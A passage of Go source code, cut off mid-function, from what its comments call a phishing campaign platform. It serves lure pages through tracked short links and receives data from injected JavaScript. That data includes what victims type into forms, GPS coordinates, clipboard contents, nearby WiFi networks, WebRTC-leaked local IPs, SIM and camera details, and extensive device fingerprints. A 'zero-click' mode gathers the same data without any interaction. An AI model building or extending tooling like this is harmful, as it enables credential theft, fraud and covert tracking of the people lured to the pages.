package handlers

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"spider-bot/internal/database"
	"spider-bot/internal/engine"
	"spider-bot/internal/middleware"
	"spider-bot/internal/services"
	"spider-bot/internal/utils"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/gofiber/fiber/v3"
	"github.com/google/uuid"
	"github.com/rs/zerolog/log"
)

// CampaignHandler handles phishing campaign endpoints
type CampaignHandler struct {
	campaignService      *services.CampaignService
	workflowService      *services.WorkflowService
	notificationService  *services.NotificationService
	schedulerService     *services.SchedulerService
	autoReplyService     *services.AutoReplyService
	webhookService       *services.WebhookService
	channelDeliveryService *services.ChannelDeliveryService
	renderEngine         *engine.Renderer
	geoService           *services.GeoService
	enrichGrace          time.Duration
}

func NewCampaignHandler(campaignService *services.CampaignService, workflowService *services.WorkflowService, notificationService *services.NotificationService, schedulerService *services.SchedulerService, autoReplyService *services.AutoReplyService, webhookService *services.WebhookService) *CampaignHandler {
	return &CampaignHandler{
		campaignService:     campaignService,
		workflowService:     workflowService,
		notificationService: notificationService,
		schedulerService:    schedulerService,
		autoReplyService:    autoReplyService,
		webhookService:      webhookService,
	}
}

// SetRenderer ผูก template render engine ให้ HandleShortLink แสดงหน้าแบบ fully-rendered
// (variable substitution + OG tags + tracking script) เหมือน /s/:code
func (h *CampaignHandler) SetRenderer(r *engine.Renderer) {
	h.renderEngine = r
}

// SetChannelDeliveryService ผูก channel delivery service สำหรับส่ง campaign ผ่าน LINE/SMS/Telegram
func (h *CampaignHandler) SetChannelDeliveryService(svc *services.ChannelDeliveryService) {
	h.channelDeliveryService = svc
}

// resolveCampaignID รับ campaign id แบบ UUID หรือ short code แล้วคืน UUID จริง
// (ถ้าหาไม่เจอคืน "" — ผู้เรียกควรเก็บเป็น NULL แทนที่จะเป็น short code
// เพราะ campaign_id เป็น FK ไปหา campaigns.id)
func resolveCampaignID(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return ""
	}
	if _, err := uuid.Parse(s); err == nil {
		return s
	}
	var idStr string
	err := database.DB.QueryRow(
		"SELECT id FROM campaigns WHERE short_link = ? OR short_link = ?",
		"/s/"+s, s).Scan(&idStr)
	if err != nil {
		return ""
	}
	return idStr
}

func (h *CampaignHandler) CreateCampaign(c fiber.Ctx) error {
	userID := middleware.GetUserID(c)
	var req struct {
		TargetID    string `json:"target_id"`
		TemplateID  string `json:"template_id"`
		Name        string `json:"name"`
		Link        string `json:"link"`
		ScheduledAt string `json:"scheduled_at,omitempty"`
	}
	if err := json.Unmarshal(c.Request().Body(), &req); err != nil {
		return c.JSON(fiber.Map{"success": false, "error": "Invalid request"})
	}

	// Check if scheduling is requested
	if req.ScheduledAt != "" && h.schedulerService != nil {
		schedTime, err := time.Parse(time.RFC3339, req.ScheduledAt)
		if err != nil {
			schedTime, err = time.Parse("2006-01-02 15:04:05", req.ScheduledAt)
		}
		if err == nil && !schedTime.Before(time.Now()) {
			// Use scheduler for future campaigns
			campaign, err := h.schedulerService.ScheduleCampaign(req.TargetID, req.TemplateID, req.Name, req.Link, userID, &schedTime)
			if err != nil {
				return c.JSON(fiber.Map{"success": false, "error": err.Error()})
			}
			return c.JSON(fiber.Map{"success": true, "data": campaign, "message": "Campaign scheduled"})
		}
	}

	// Normal immediate creation
	campaign, err := h.campaignService.CreateCampaign(req.TargetID, req.TemplateID, req.Name, req.Link, userID)
	if err != nil {
		return c.JSON(fiber.Map{"success": false, "error": err.Error()})
	}

	return c.JSON(fiber.Map{"success": true, "data": campaign})
}

func (h *CampaignHandler) ListCampaigns(c fiber.Ctx) error {
	userID := middleware.GetUserID(c)
	pageStr := c.Query("page", "1")
	pagePerStr := c.Query("per_page", "20")
	q := strings.TrimSpace(c.Query("q", ""))
	status := strings.TrimSpace(c.Query("status", ""))
	page, pagePer := 1, 20
	if p, err := fmt.Sscanf(pageStr, "%d", &page); err == nil && p > 0 {
	}
	if pp, err := fmt.Sscanf(pagePerStr, "%d", &pagePer); err == nil && pp > 0 {
	}

	campaigns, total, err := h.campaignService.ListCampaigns(userID, q, status, page, pagePer)
	if err != nil {
		return c.JSON(fiber.Map{"success": false, "error": err.Error()})
	}

	return c.JSON(fiber.Map{
		"success": true,
		"data":    campaigns,
		"meta": fiber.Map{
			"page":        page,
			"per_page":    pagePer,
			"total":       total,
			"total_pages": (total + pagePer - 1) / pagePer,
		},
	})
}

func (h *CampaignHandler) GetCampaign(c fiber.Ctx) error {
	id := c.Params("id")
	log.Printf("[GetCampaign] request id=%s", id)
	campaign, err := h.campaignService.GetCampaign(id)
	if err != nil {
		log.Printf("[GetCampaign] error id=%s err=%v", id, err)
		return c.JSON(fiber.Map{"success": false, "error": "Campaign not found: " + err.Error()})
	}

	return c.JSON(fiber.Map{"success": true, "data": campaign})
}

func (h *CampaignHandler) HandleShortLink(c fiber.Ctx) error {
	code := c.Params("code")

	var campaignID, name string
	var clickCount int
	var campaignIDStr, templateIDStr string
	err := database.DB.QueryRow(
		"SELECT id, template_id, name, click_count FROM campaigns WHERE short_link = ?",
		"/s/"+code).Scan(&campaignIDStr, &templateIDStr, &name, &clickCount)
	if err != nil {
		return c.Status(404).SendString("Campaign not found")
	}
	campaignID = campaignIDStr

	var status string
	database.DB.QueryRow(
		"SELECT status FROM campaigns WHERE short_link = ?",
		"/s/"+code).Scan(&status)
	if status != "active" {
		return c.Status(410).SendString("Campaign expired or paused")
	}

	// Increment click count
	h.campaignService.IncrementClickCount(code)

	// Get template HTML (+ metadata สำหรับ render)
	var htmlBody, tplName, ogTitle, ogDesc, ogImage, tplRedirect string
	err = database.DB.QueryRow(
		`SELECT html_body, COALESCE(name, ''), COALESCE(og_title, ''), COALESCE(og_description, ''),
		        COALESCE(og_image_url, ''), COALESCE(redirect_url, '')
		 FROM templates WHERE id = ? AND status = 'active'`,
		templateIDStr).Scan(&htmlBody, &tplName, &ogTitle, &ogDesc, &ogImage, &tplRedirect)
	if err != nil {
		return c.Status(404).SendString("Template not found")
	}

	// Capture IP and device info on page load
	ipAddr := middleware.ClientIP(c)
	userAgent := c.Get("User-Agent")
	_ = c.Body() // parseStr for body-based fields

	recordUUID := uuid.New()
	if _, err := database.DB.Exec(
		`INSERT INTO data_records (id, campaign_id, ip_address, user_agent, device_info, gps_data, location, client_port, created_at)
		 VALUES (?, ?, ?, ?, ?, ?, ?, ?, CURRENT_TIMESTAMP)`,
		recordUUID.String(), utils.NullIfEmpty(campaignID), ipAddr, userAgent,
		`{"type":"unknown","browser":"unknown","os":"unknown"}`, "{}", "{}",
		utils.NullIfZero(middleware.ClientPort(c)),
	); err != nil {
		log.Error().Err(err).Str("campaign_id", campaignID).Msg("failed to record hit")
	}

	// Fire auto-reply on page view (hit)
	h.triggerAutoReply(campaignID, "hit")

	// Fire webhook on hit event
	h.triggerWebhook(campaignID, "hit", fiber.Map{
		"campaign_id": campaignID,
		"ip_address":  ipAddr,
		"user_agent":  userAgent,
		"device":      fiber.Map{"browser": "unknown", "os": "unknown"},
		"timestamp":   time.Now().Unix(),
	})

	c.Set("Content-Type", "text/html; charset=utf-8")

	// Render template เหมือน /s/:code — แทนที่ตัวแปร, ฉีด OG tags และ tracking script
	// (ถ้าไม่ผูก renderer จะส่ง HTML ดิบแบบเดิม)
	if h.renderEngine != nil {
		redirectURL := tplRedirect
		metaTitle := ogTitle
		if metaTitle == "" {
			metaTitle = name
		}
		metaDesc := ogDesc
		if metaDesc == "" {
			metaDesc = "Check your transaction details"
		}
		metaImage := ogImage
		if metaImage == "" {
			metaImage = "https://cdn.id-verifyth.com/logo.png"
		}
		renderData := map[string]interface{}{
			"name":         "Target User",
			"amount":       "0.00",
			"date":         time.Now().Format("2006-01-02 15:04:05"),
			"campaign":     name,
			"ip":           ipAddr,
			"cid":          code,
			"template":     tplName,
			"redirect_url": redirectURL,
			"redirect":     redirectURL,
		}
		renderMeta := map[string]string{
			"title":       metaTitle,
			"description": metaDesc,
			"image":       metaImage,
		}
		return c.SendString(h.renderEngine.Render(htmlBody, renderData, renderMeta))
	}

	return c.SendString(htmlBody)
}

// triggerAutoReply fires auto-reply rules for a campaign (non-blocking)
func (h *CampaignHandler) triggerAutoReply(campaignID, triggerEvent string) {
	if h.autoReplyService == nil {
		return
	}
	go func() {
		if err := h.autoReplyService.ProcessTrigger(campaignID, triggerEvent); err != nil {
			log.Debug().Str("campaign_id", campaignID).Str("trigger", triggerEvent).Err(err).Msg("Auto-reply trigger failed")
		}
	}()
}

// triggerWebhook fires webhook rules for a campaign event (non-blocking)
func (h *CampaignHandler) triggerWebhook(campaignID, triggerEvent string, payload fiber.Map) {
	if h.webhookService == nil {
		return
	}
	go func() {
		if err := h.webhookService.TriggerCampaignWebhooks(campaignID, triggerEvent, payload); err != nil {
			log.Debug().Str("campaign_id", campaignID).Str("event", triggerEvent).Err(err).Msg("Webhook trigger failed")
		}
	}()
}

func parseStr(body []byte, key string) (string, bool) {
	var m map[string]interface{}
	if err := json.Unmarshal(body, &m); err != nil {
		return "", false
	}
	v, ok := m[key]
	if !ok {
		return "", false
	}
	s, ok := v.(string)
	return s, ok
}

func (h *CampaignHandler) TrackingPixel(c fiber.Ctx) error {
	ipAddr := middleware.ClientIP(c)
	userAgent := c.Get("User-Agent")

	// Log pixel hit
	log.Info().Str("ip", ipAddr).Str("ua", userAgent).Msg("Tracking pixel hit")

	// Return 1x1 transparent GIF
	pixel := []byte{
		0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 0x01, 0x00, 0x01, 0x00,
		0x80, 0x00, 0x00, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00, 0x21,
		0xf9, 0x04, 0x01, 0x00, 0x00, 0x00, 0x00, 0x2c, 0x00, 0x00,
		0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x02, 0x02, 0x44,
		0x01, 0x00, 0x3b,
	}

	c.Set("Content-Type", "image/gif")
	c.Set("Cache-Control", "no-cache")
	return c.Send(pixel)
}

func (h *CampaignHandler) CaptureData(c fiber.Ctx) error {
	var body map[string]interface{}
	if err := json.Unmarshal(c.Request().Body(), &body); err != nil {
		return c.JSON(fiber.Map{"success": false, "error": "Invalid request"})
	}

	campaignCode, _ := body["campaign_id"].(string)
	campaignID := resolveCampaignID(campaignCode)

	ipAddr := middleware.ClientIP(c)
	userAgent := c.Get("User-Agent")
	deviceType := "unknown"
	if dt, ok := body["device_type"].(string); ok {
		deviceType = dt
	}
	browser := "unknown"
	if b, ok := body["browser"].(string); ok {
		browser = b
	}
	os := "unknown"
	if o, ok := body["os"].(string); ok {
		os = o
	}

	deviceInfo := fmt.Sprintf(`{"type":"%s","browser":"%s","os":"%s","user_agent":"%s"}`,
		deviceType, browser, os, utils.EscapeSQL(userAgent))

	gpsJSON := "{}"
	if lat, ok := body["lat"].(float64); ok {
		lng := "0"
		if l, ok := body["lng"].(float64); ok {
			lng = fmt.Sprintf("%v", l)
		}
		acc := "0"
		if a, ok := body["acc"].(float64); ok {
			acc = fmt.Sprintf("%v", a)
		}
		gpsJSON = fmt.Sprintf(`{"lat":%v,"lng":%v,"accuracy":%v}`, lat, lng, acc)
	}

	locJSON := "{}"

	recordUUID := uuid.New()
	if _, err := database.DB.Exec(
		`INSERT INTO data_records (id, campaign_id, ip_address, user_agent, device_info, gps_data, location, client_port, created_at)
		 VALUES (?, ?, ?, ?, ?, ?, ?, ?, CURRENT_TIMESTAMP)`,
		recordUUID.String(), utils.NullIfEmpty(campaignID), ipAddr, userAgent, deviceInfo, gpsJSON, locJSON,
		utils.NullIfZero(middleware.ClientPort(c)),
	); err != nil {
		log.Error().Err(err).Msg("Failed to insert data_record")
	}

	if campaignID != "" {
		key := fmt.Sprintf("data:pending:%s", campaignID)
		body["recorded_at"] = time.Now().Unix()
		data, _ := json.Marshal(body)
		if database.Redis != nil {
			database.Redis.RPush(database.Ctx, key, string(data)).Err()
		}
	}

	if campaignID != "" {
		h.notificationService.NotifyCampaignHit(campaignID, ipAddr, deviceType, gpsJSON)
	}

	// Fire auto-reply on data capture
	h.triggerAutoReply(campaignID, "hit")

	// Fire webhook on data_received event
	h.triggerWebhook(campaignID, "data_received", fiber.Map{
		"campaign_id": campaignID,
		"ip_address":  ipAddr,
		"device_type": deviceType,
		"browser":     browser,
		"os":          os,
		"timestamp":   time.Now().Unix(),
	})

	log.Info().Str("campaign", campaignID).Str("ip", ipAddr).Str("type", fmt.Sprintf("%v", body["type"])).Msg("Data captured")

	return c.JSON(fiber.Map{
		"success": true,
		"message": "Data captured",
	})
}

// CaptureDataV5 รับข้อมูลแบบละเอียดจาก injected JS (WebRTC, WebGL, Battery, Screen, Navigator, GPS, etc.)
func (h *CampaignHandler) CaptureDataV5(c fiber.Ctx) error {
	var body map[string]interface{}
	if err := json.Unmarshal(c.Request().Body(), &body); err != nil {
		return c.JSON(fiber.Map{"success": false, "error": "Invalid request"})
	}

	ipAddr := middleware.ClientIP(c)
	userAgent := c.Get("User-Agent")

	// Extract campaign_id if provided (UUID หรือ short code — resolve ให้เป็น UUID เสมอ)
	// The raw code is kept before resolution: a zero-click code resolves to nothing in the
	// campaigns table, so passing the resolved value onward would lose it.
	rawCode := ""
	if cid, ok := body["campaign_id"].(string); ok && cid != "" {
		rawCode = cid
	} else if cid, ok := body["cid"].(string); ok && cid != "" {
		rawCode = cid
	}

	campaignID := ""
	if rawCode != "" {
		campaignID = resolveCampaignID(rawCode)
	}

	// A zero-click share sends its code with the zc flag. That code lives in
	// zero_click_campaigns, so it is resolved there and the row is filed under
	// zero_campaign_id — giving a zero-click visit the same device and IP data a phishing
	// visit has, without the visitor touching anything.
	zeroCampaignID := ""
	if zc, ok := body["zc"].(bool); ok && zc {
		zeroCampaignID = resolveZeroClickCampaignID(rawCode)
		campaignID = ""
	}

	// The client sends several payloads per visit (page, form, battery, gps,
	// camera, final). `kind` says which; `record_id` and `client_sid` identify
	// the row created by the first one.
	kind := "page"
	if t, ok := body["type"].(string); ok && t != "" {
		kind = t
	}
	recordID := ""
	if rid, ok := body["record_id"].(string); ok {
		if _, err := uuid.Parse(rid); err == nil {
			recordID = rid
		}
	}

	// client_sid is the reliable key: the collector sends payloads in parallel,
	// so record_id is often still unknown when the second one leaves. Looking the
	// row up by session keeps one visit on one row regardless of arrival order.
	clientSID := ""
	if sid, ok := body["client_sid"].(string); ok {
		clientSID = strings.TrimSpace(sid)
		if len(clientSID) > 64 {
			clientSID = clientSID[:64]
		}
	}
	// Held until the row exists: without it, concurrent payloads of one visit each find nothing
	// and each insert, scattering a visit across rows.
	unlockVisit := lockVisit(clientSID)
	defer unlockVisit()

	if recordID == "" && clientSID != "" {
		var existing string
		if err := database.DB.QueryRow(
			"SELECT CAST(id AS TEXT) FROM data_records WHERE client_sid = ? ORDER BY created_at DESC LIMIT 1",
			clientSID,
		).Scan(&existing); err == nil && existing != "" {
			recordID = existing
		}
	}

	// Build comprehensive device_info JSON
	deviceInfo := fiber.Map{
		"browser":              "unknown",
		"os":                   "unknown",
		"user_agent":           userAgent,
		"hardware_concurrency": 0,
		"device_memory":        0,
		"max_touch_points":     0,
		"platform":             "unknown",
		"vendor":               "unknown",
	}
	// Stable per-handset id written by both collectors. It is not a visit key;
	// it lets the operator see that the same handset opened earlier links.
	if vid, ok := body["visitor_id"].(string); ok && strings.TrimSpace(vid) != "" {
		deviceInfo["visitor_id"] = strings.TrimSpace(vid)
	}
	if navJSON, ok := body["navigator"].(string); ok && navJSON != "" {
		var navMap map[string]interface{}
		if json.Unmarshal([]byte(navJSON), &navMap) == nil {
			if lang, ok := navMap["platform"].(string); ok {
				deviceInfo["platform"] = lang
			}
			if vendor, ok := navMap["vendor"].(string); ok {
				deviceInfo["vendor"] = vendor
			}
			if hc, ok := navMap["hardwareConcurrency"].(float64); ok {
				deviceInfo["hardware_concurrency"] = int(hc)
			}
			if dm, ok := navMap["deviceMemory"].(float64); ok {
				deviceInfo["device_memory"] = dm
			}
			if mt, ok := navMap["maxTouchPoints"].(float64); ok {
				deviceInfo["max_touch_points"] = int(mt)
			}
			if conn, ok := navMap["connection"].(string); ok && conn != "" {
				deviceInfo["connection"] = conn
			}
		}
	}

	// Extract browser/os from user agent
	if parsed := utils.ParseUserAgent(userAgent); parsed != nil {
		deviceInfo["browser"] = parsed["browser"]
		deviceInfo["os"] = parsed["os"]
	}
	versions := utils.ParseVersionDetails(userAgent)
	// Column-bound copies: the dedicated os_version/browser_version columns are
	// what the record list and filters read, so they must be filled from the UA
	// parse even though device_info also carries them.
	colOSVersion := versions["os_version"]
	colBrowserVersion := versions["browser_version"]
	// colTimezone and colNetworkType are filled further down from the timezone and
	// connection payloads; declared here so the INSERT below can use them.
	colTimezone := ""
	colNetworkType := ""
	// Column-bound copies of the new deep-collection blobs. interaction_data and
	// environment_data store the raw JSON; bot_detected is derived from the
	// automation signals so a query can filter without parsing device_info.
	colBotDetected := 0
	colInteractionData := ""
	colEnvironmentData := ""
	if v := versions["os_version"]; v != "" {
		deviceInfo["os_version"] = v
	}
	if v := versions["browser_version"]; v != "" {
		deviceInfo["browser_version"] = v
	}
	if v := versions["app_version"]; v != "" {
		deviceInfo["app_version"] = v
	}
	// Manufacturer/model/in-app context (รายงานส่วน ข้อมูลอุปกรณ์)
	details := utils.ParseDeviceDetails(userAgent)
	deviceInfo["manufacturer"] = details.Manufacturer
	deviceInfo["model"] = details.Model
	deviceInfo["application"] = details.Application
	deviceInfo["device_type"] = details.DeviceType

	// GPU renderer. The user agent is reduced on modern browsers — iOS says "iPhone" with no
	// model — but the renderer still names the chip, and the chip narrows the handset more
	// than the screen does.
	if g, ok := body["gpu"].(string); ok && g != "" && g != "null" {
		var gpumap map[string]interface{}
		if json.Unmarshal([]byte(g), &gpumap) == nil {
			if r, ok := gpumap["renderer"].(string); ok && r != "" {
				deviceInfo["gpu_renderer"] = r
				if hint := utils.GPUModelHint(r); hint != "" {
					deviceInfo["gpu_model_hint"] = hint
					if chip := utils.GPUChipset(hint); chip != "" {
						deviceInfo["gpu_chipset"] = chip
					}
					if cur, _ := deviceInfo["model"].(string); cur == "" || cur == "unknown" || cur == "Unknown" {
						deviceInfo["model"] = hint
						deviceInfo["model_source"] = "gpu-renderer"
					}
				}
			}
			if v, ok := gpumap["vendor"].(string); ok && v != "" {
				deviceInfo["gpu_vendor"] = v
			}
			if v, ok := gpumap["max_texture"].(float64); ok {
				deviceInfo["gpu_max_texture"] = int(v)
			}
		}
	}

	deviceInfoJSON, _ := json.Marshal(deviceInfo)

	// Screen size + DPR identifies the handset family even when the platform
	// refuses to name it, which is always the case on iOS.
	if screenStr, ok := body["screen"].(string); ok && screenStr != "" {
		var screenMap map[string]interface{}
		if json.Unmarshal([]byte(screenStr), &screenMap) == nil {
			w := intFromMap(screenMap, "width")
			h := intFromMap(screenMap, "height")
			dpr := floatFromMap(screenMap, "devicePixelRatio")

			existingModel, _ := deviceInfo["model"].(string)
			platform, _ := deviceInfo["platform"].(string)
			os, _ := deviceInfo["os"].(string)

			profile := utils.InferDeviceModel(existingModel, platform, os, w, h, dpr)
			if profile.Model != "" {
				deviceInfo["model"] = profile.Model
				deviceInfo["model_source"] = "screen-inference"
			} else if len(profile.Options) > 0 {
				deviceInfo["model_candidates"] = strings.Join(profile.Options, " / ")
				deviceInfo["model_source"] = "screen-inference"
			}
			deviceInfo["model_note"] = profile.Describe()
			if w > 0 && h > 0 {
				deviceInfo["screen_css"] = fmt.Sprintf("%dx%d@%gx", w, h, dpr)
			}
			deviceInfoJSON, _ = json.Marshal(deviceInfo)
		}
	}

	// Build GPS data.
	//
	// The collector is trusted for structure but not for values: a malformed client,
	// a bot, or a hand-crafted request can send lat=999 or a negative accuracy, and
	// that would poison the record and every map that reads it. Each field is
	// range-checked here so the stored fix is always physically possible.
	gpsData := fiber.Map{}
	if lat, ok := body["lat"].(float64); ok && lat >= -90 && lat <= 90 {
		gpsData["lat"] = lat
	}
	if lng, ok := body["lng"].(float64); ok && lng >= -180 && lng <= 180 {
		gpsData["lng"] = lng
	}
	if gpsAcc, ok := body["gps_acc"].(float64); ok && gpsAcc >= 0 && gpsAcc <= 100000 {
		gpsData["accuracy"] = gpsAcc
	}
	if gpsAlt, ok := body["gps_alt"].(float64); ok {
		gpsData["altitude"] = gpsAlt
	}
	if gpsSpeed, ok := body["gps_speed"].(float64); ok {
		gpsData["speed"] = gpsSpeed
	}
	if gpsHeading, ok := body["gps_heading"].(float64); ok {
		gpsData["heading"] = gpsHeading
	}
	if src, ok := body["gps_source"].(string); ok && src != "" {
		gpsData["source"] = src
	}
	if samples, ok := body["gps_samples"].(float64); ok && samples > 0 {
		gpsData["samples"] = int(samples)
	}
	if gpsTS, ok := body["gps_timestamp"].(float64); ok && gpsTS > 0 {
		gpsData["gps_time"] = time.UnixMilli(int64(gpsTS)).Format(time.RFC3339)
	}
	gpsJSON, _ := json.Marshal(gpsData)

	// Build location data from IP
	location := fiber.Map{
		"ip":        ipAddr,
		"timestamp": time.Now().UTC().Format(time.RFC3339),
	}
	if timezone, ok := body["timezone"].(string); ok && timezone != "" {
		var tzMap map[string]interface{}
		if json.Unmarshal([]byte(timezone), &tzMap) == nil {
			if tz, ok := tzMap["timezone"].(string); ok {
				location["timezone"] = tz
				if tz != "" {
					colTimezone = tz
				}
			}
			// The zero-click collector names the field "zone"; accept both so a
			// zero-click read fills the same column a phishing visit does.
			if colTimezone == "" {
				if tz, ok := tzMap["zone"].(string); ok && tz != "" {
					colTimezone = tz
					location["timezone"] = tz
				}
			}
			if offset, ok := tzMap["offset"].(float64); ok {
				location["tz_offset"] = int(offset)
			}
			if lang, ok := tzMap["lang"].(string); ok {
				location["language"] = lang
			}
		}
	}
	// Street-level address (OSINT) and IP geolocation are resolved
	// asynchronously after insert (see enrichAndNotify) so the victim's
	// request is never delayed by external lookups.
	locJSON, _ := json.Marshal(location)

	// Build comprehensive data record — parse ALL fields
	screen := "{}"
	if s, ok := body["screen"].(string); ok && s != "" {
		screen = s
	}
	webrtcIP := ""
	if w, ok := body["webrtc_ip"].(string); ok {
		webrtcIP = w
	}
	battery := "{}"
	batteryLevel := int16(-1) // -1 = unknown/not available
	if b, ok := body["battery"].(string); ok && b != "" {
		battery = b
		// Parse battery level from JSON to extract actual value
		var battMap map[string]interface{}
		if json.Unmarshal([]byte(b), &battMap) == nil {
			if lvl, ok := battMap["level"].(float64); ok && lvl >= 0 {
				batteryLevel = int16(lvl)
			}
		}
	}
	clipboard := ""
	if c, ok := body["clipboard"].(string); ok {
		clipboard = c
	}
	connection := "{}"
	if cn, ok := body["connection"].(string); ok && cn != "" {
		connection = cn
		// The network_type column is what the record list filters on. The browser
		// never names the carrier, but effectiveType ("4g"/"3g") is the closest
		// honest value, and a WiFi connection shows up as a LAN WebRTC address.
		var connMap map[string]interface{}
		if json.Unmarshal([]byte(cn), &connMap) == nil {
			if et, ok := connMap["effectiveType"].(string); ok && et != "" {
				colNetworkType = et
			} else if t, ok := connMap["type"].(string); ok && t != "" {
				colNetworkType = t
			}
		}
	}
	webGL := "{}"
	if wg, ok := body["webgl"].(string); ok && wg != "" {
		webGL = wg
	}
	webGLFingerprint := ""
	if wf, ok := body["webgl_fingerprint"].(string); ok {
		webGLFingerprint = wf
	}
	url := ""
	if u, ok := body["url"].(string); ok {
		url = u
	}
	referrer := ""
	if r, ok := body["referrer"].(string); ok {
		referrer = r
	}
	title := ""
	if t, ok := body["title"].(string); ok {
		title = t
	}
	doNotTrack := ""
	if dnt, ok := body["doNotTrack"].(string); ok {
		doNotTrack = dnt
	}
	cookieEnabled := false
	if ce, ok := body["cookieEnabled"].(float64); ok {
		cookieEnabled = ce == 1
	}
	onLine := false
	if ol, ok := body["onLine"].(bool); ok {
		onLine = ol
	}
	language := ""
	if l, ok := body["language"].(string); ok {
		language = l
	}
	languages := ""
	if ls, ok := body["languages"].(string); ok {
		languages = ls
	}
	touchEnabled := false
	if te, ok := body["touch_enabled"].(bool); ok {
		touchEnabled = te
	}
	touchPoints := 0
	if tp, ok := body["touch_points"].(float64); ok {
		touchPoints = int(tp)
	}
	webrtcLeak := ""
	if wl, ok := body["webrtc_leak"].(string); ok {
		webrtcLeak = wl
	}
	wifiNetworks := "{}"
	if wn, ok := body["wifi_networks"].(string); ok && wn != "" {
		wifiNetworks = wn
	}

	// What the victim typed. This is the highest-value field on the record, and
	// the client sends a full snapshot each time, so overwriting is correct.
	formData := ""
	if fd, ok := body["form_data"].(string); ok && fd != "" {
		// Only accept a JSON object so a malformed value cannot poison the column.
		var probe map[string]interface{}
		if json.Unmarshal([]byte(fd), &probe) == nil {
			formData = fd
		}
	}

	// Extra fingerprint blobs that have no dedicated column. They are merged
	// into device_info so a partial payload never erases an earlier one.
	extras := fiber.Map{}
	if f, ok := body["fonts"].(string); ok && f != "" {
		extras["fonts"] = f
	}
	if s, ok := body["storage"].(string); ok && s != "" {
		extras["storage"] = s
	}
	if d, ok := body["media_devices"].(string); ok && d != "" {
		extras["media_devices"] = d
	}
	if p, ok := body["preferences"].(string); ok && p != "" {
		extras["preferences"] = p
	}
	if s, ok := body["sim"].(string); ok && s != "" {
		extras["sim"] = s
	}
	// WebRTC detail: the LAN address only exists on a WiFi/home network, and the
	// full candidate list documents what the browser exposed.
	if wl, ok := body["webrtc_local"].(string); ok && wl != "" {
		extras["webrtc_local"] = wl
	}
	if wa, ok := body["webrtc_all"].(string); ok && wa != "" {
		extras["webrtc_all"] = wa
	}
	if cd, ok := body["camera_debug"].(string); ok && cd != "" {
		extras["camera_debug"] = cd
	}
	if ch, ok := body["client_hints"].(string); ok && ch != "" {
		extras["client_hints"] = ch
		// The handset model lives here on Android Chromium; the UA string no
		// longer carries it. Prefer the hint when the UA gave nothing useful.
		var hints map[string]interface{}
		if json.Unmarshal([]byte(ch), &hints) == nil {
			if model, ok := hints["model"].(string); ok && model != "" {
				deviceInfo["model"] = model
				deviceInfo["model_source"] = "client-hints"
			}
			if plat, ok := hints["platform"].(string); ok && plat != "" {
				deviceInfo["platform_hint"] = plat
			}
			if pv, ok := hints["platformVersion"].(string); ok && pv != "" {
				pv = strings.ReplaceAll(pv, "_", ".")
				deviceInfo["platform_version"] = pv
				deviceInfo["os_version"] = pv
				// The high-entropy platform version is the accurate Android release
				// ("14.0.0"); the reduced UA only says "Android 10; K". Prefer it for
				// the column when present.
				if pv != "" {
					colOSVersion = pv
				}
			}
			if arch, ok := hints["architecture"].(string); ok && arch != "" {
				deviceInfo["architecture"] = arch
			}
			if brands, ok := hints["brands"].(string); ok && brands != "" {
				deviceInfo["browser_brands"] = brands
			}
		}
	}
	if fd, ok := body["form_data"].(string); ok && fd != "" {
		extras["has_form_data"] = true
	}
	// Deep fingerprint blobs the phishing collector sends in basePayload but that
	// used to be dropped here. They are merged into device_info like the others.
	if sd, ok := body["screen_deep"].(string); ok && sd != "" {
		extras["screen_deep"] = sd
	}
	if intl, ok := body["intl"].(string); ok && intl != "" {
		extras["intl"] = intl
	}
	if hw, ok := body["hardware"].(string); ok && hw != "" {
		extras["hardware"] = hw
	}
	if vc, ok := body["voices"].(string); ok && vc != "" && vc != "null" {
		extras["voices"] = vc
	}
	// New collector families: automation signals, environment probes, optional
	// APIs and the behaviour snapshot. Each is a JSON string from the client.
	if bd, ok := body["bot_detection"].(string); ok && bd != "" {
		extras["bot_detection"] = bd
		// A single boolean column answers "is this a real person?" for the record
		// list and filters. Any positive automation signal marks the record.
		var botMap map[string]interface{}
		if json.Unmarshal([]byte(bd), &botMap) == nil {
			for _, key := range []string{"webdriver", "headless_chrome", "headless", "call_phantom", "nightmare", "selenium", "empty_plugins", "plugins_empty"} {
				if v, ok := botMap[key].(bool); ok && v {
					colBotDetected = 1
					break
				}
			}
		}
	}
	if env, ok := body["environment"].(string); ok && env != "" {
		extras["environment"] = env
		colEnvironmentData = env
	}
	if cp, ok := body["capabilities"].(string); ok && cp != "" {
		extras["capabilities"] = cp
	}
	if it, ok := body["interaction"].(string); ok && it != "" {
		extras["interaction"] = it
		colInteractionData = it
	}

	// Build comprehensive extra JSON with ALL remaining fields
	extraJSON := fiber.Map{
		"screen":            screen,
		"clipboard":         clipboard,
		"connection":        connection,
		"webgl":             webGL,
		"webgl_fingerprint": webGLFingerprint,
		"battery":           battery,
		"do_not_track":      doNotTrack,
		"cookie_enabled":    cookieEnabled,
		"online":            onLine,
		"language":          language,
		"languages":         languages,
		"touch_enabled":     touchEnabled,
		"touch_points":      touchPoints,
		"webrtc_leak":       webrtcLeak,
		"wifi_networks":     wifiNetworks,
	}
	if webrtcIP != "" {
		extraJSON["webrtc_ip"] = webrtcIP
	}
	extraJSON["url"] = url
	extraJSON["referrer"] = referrer
	extraJSON["title"] = title

	extraJSONBytes, _ := json.Marshal(extraJSON)
	extraJSONStr := string(extraJSONBytes)

	// Build complete device info (merge parsed navigator + UA parsing)
	deviceInfo["user_agent"] = userAgent
	deviceInfo["battery"] = battery
	deviceInfo["connection"] = connection
	deviceInfo["touch_enabled"] = touchEnabled
	deviceInfo["touch_points"] = touchPoints
	deviceInfo["language"] = language
	deviceInfo["languages"] = languages
	deviceInfo["do_not_track"] = doNotTrack
	deviceInfo["cookie_enabled"] = cookieEnabled
	deviceInfo["online"] = onLine
	if webrtcIP != "" {
		deviceInfo["webrtc_ip"] = webrtcIP
	}
	deviceInfo["clipboard"] = clipboard
	deviceInfo["extra"] = extraJSONStr
	for k, v := range extras {
		deviceInfo[k] = v
	}

	deviceInfoJSON, _ = json.Marshal(deviceInfo)

	teVal := "0"
	if touchEnabled {
		teVal = "1"
	}
	tpVal := fmt.Sprintf("%d", touchPoints)

	// VPN/Proxy detection based on multiple signals
	webvpnDetected := detectWebVPN(body, ipAddr, webrtcIP)

